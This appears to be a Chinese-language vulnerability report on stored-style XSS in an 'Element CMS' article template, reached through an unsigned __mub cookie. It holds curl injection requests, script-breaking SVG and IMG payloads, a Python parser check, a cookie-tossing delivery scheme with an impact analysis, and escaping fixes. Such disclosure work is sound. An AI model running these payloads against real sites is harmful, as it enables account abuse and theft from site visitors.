# Element CMS 文章页 __mub cookie → 内联 dataLayer 脚本注入

## 0. 指纹与前置

- 响应头：`x-powered-by: Element`、`x-content-type: article`、`x-element-page-cache: HIT|MISS`
- 页面模板内含（每篇 article 都有）：
```html
<script>
    dataLayer.push({ ap_subcategories: 'inflation' });
    dataLayer.push({ user_id: '' });          <!-- 干净基线 -->
</script>
```
- `__mub` cookie：明文 JSON（`{"uid":"..."}`），无签名、无完整性校验，作用域 `.TARGET`，
  同父域任意子域（`a.TARGET`、`staging.TARGET` …）的 JS 或 HTTP 响应均可设置 → 攻击者可控。

## 1. 基线请求

```bash
curl -sS --noproxy '*' --resolve <TARGET>:443:<EDGE_IP> -A "<UA>" \
  'https://<TARGET>/<ARTICLE_SLUG>/' -D hdr_base.txt -o body_base.html

grep -n "dataLayer.push({ user_id" body_base.html
sha256sum body_base.html      # 记下，用作第 4 步对照
```

期望：`200`，`x-content-type: article`，`dataLayer.push({ user_id: '' })` 或该行不存在。

## 2. 注入

```bash
curl -sS --noproxy '*' --resolve <TARGET>:443:<EDGE_IP> -A "<UA>" \
  -H 'Cookie: __mub={"uid":"x</script><svg/onload=alert(document.domain)>"}' \
  'https://<TARGET>/<ARTICLE_SLUG>/' -D hdr_inj.txt -o body_inj.html

grep -n "user_id" body_inj.html
```

命中回显（未转义的原文）：
```html
            dataLayer.push({ ap_subcategories: '<cat>' });
            dataLayer.push({ user_id: 'x</script><svg onload="alert(document.domain)">' });
```

注意 `</script>` 已在输出中被提前闭合，浏览器把后面的 `<svg onload=...>` 当真实元素解析。

## 3. 解析器级复核（排除"只是文本回显"）

```python
from html.parser import HTMLParser
class P(HTMLParser):
    def __init__(self): super().__init__(); self.out=[]
    def handle_starttag(self, tag, attrs): self.out.append((tag.upper(), attrs))
p = P(); p.feed(open('fragment.html').read()); print(p.out)
# 期望出现 ('SVG', [('onload','alert(document.domain)')])
# 等价的 img 变体：__mub={"uid":"x</script><img src=x onerror=alert(1)>"}
#   解析结果 ('IMG', [('src','x'),('onerror','alert(1)')])
```

属性值的引号可能被后端 HTML 序列化归一（`onload=alert(document.domain)` 无引号），
这仍是解析器级逃逸，不影响执行。

## 4. 模板级（换文章）与缓存对照

```bash
# 4a 换另一篇不同分类的文章，同一 sink
curl -sS --noproxy '*' --resolve <TARGET>:443:<EDGE_IP> \
  -H 'Cookie: __mub={"uid":"x</script><svg/onload=alert(1)>"}' \
  'https://<TARGET>/<OTHER_ARTICLE_SLUG>/' | grep "user_id"

# 4b 不带 cookie 重取原 URL → 必须是干净基线
curl -sS --noproxy '*' --resolve <TARGET>:443:<EDGE_IP> \
  'https://<TARGET>/<ARTICLE_SLUG>/' | tee body_clean2.html
sha256sum body_clean2.html     # 与第 1 步一致；grep alert 应为 0
```
4a 命中 ⇒ 模板级（覆盖全站 article）。
4b 干净 ⇒ 按请求替换，未写回共享页缓存 ⇒ 不是缓存投毒，投递模型为"让受害者持有该 cookie"。

## 5. 投递与影响力

- 写入 `__mub`（任一即可）：`*.TARGET` 子域上的 XSS / 被接管的子域响应 / 同域任意可写 Cookie 的接口
  （cookie tossing：父域 cookie 会随所有子域请求发送）。
- 之后受害者访问任意 `TARGET` 文章页即执行攻击者 JS：读/改页面、挂 0x0 iframe 控制帧、
  调站内带 cookie 的接口（CSRF 面被绕过）。
- 由于 cookie 持久存在，效果接近持久化，而非纯一次性反射。

## 6. 修复侧要点（判据）

- 该 sink 需在 SSR 输出时对进入 JS 字符串的 cookie 值做 JSON/JS 转义，并显式替换 `<` `>` `/`
  （`</script>` 必须变为 `<\/script>` 或 `\u003c\/script\u003e`）。
- 校验响应用例：带 `{"uid":"x</script><svg/onload=1>"}` 请求，响应体中不得出现原样 `</script>`。
